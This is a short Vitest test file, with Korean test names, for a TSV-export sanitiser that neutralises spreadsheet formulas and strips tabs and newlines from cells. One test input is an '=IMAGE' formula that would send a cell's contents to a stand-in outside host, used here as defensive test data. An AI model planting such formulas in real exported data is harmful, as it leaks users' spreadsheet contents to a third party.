import { describe, expect, it } from 'vitest';
import { tsvCell, tsvRow } from './tsv';

describe('tsvCell — 표 복사 한 칸', () => {
  it('수식으로 읽힐 값은 글자로 바꾼다', () => {
    expect(tsvCell('=IMAGE("https://x.example/?"&B3)')).toBe(`'=IMAGE("https://x.example/?"&B3)`);
    for (const v of ['+1', '-1', '@a']) expect(tsvCell(v)).toBe(`'${v}`);
  });
  it('칸 안의 탭·줄바꿈은 공백이 된다(칸이 밀리지 않는다)', () => {
    expect(tsvRow(['홍길동\t=HYPERLINK("x")', '10:00'])).toBe(`홍길동 =HYPERLINK("x")\t10:00`);
    expect(tsvCell('첫줄\r\n둘째')).toBe('첫줄 둘째');
  });
  it('평범한 값은 그대로', () => {
    expect(tsvRow(['10:00', '홍길동', ''])).toBe('10:00\t홍길동\t');
  });
});
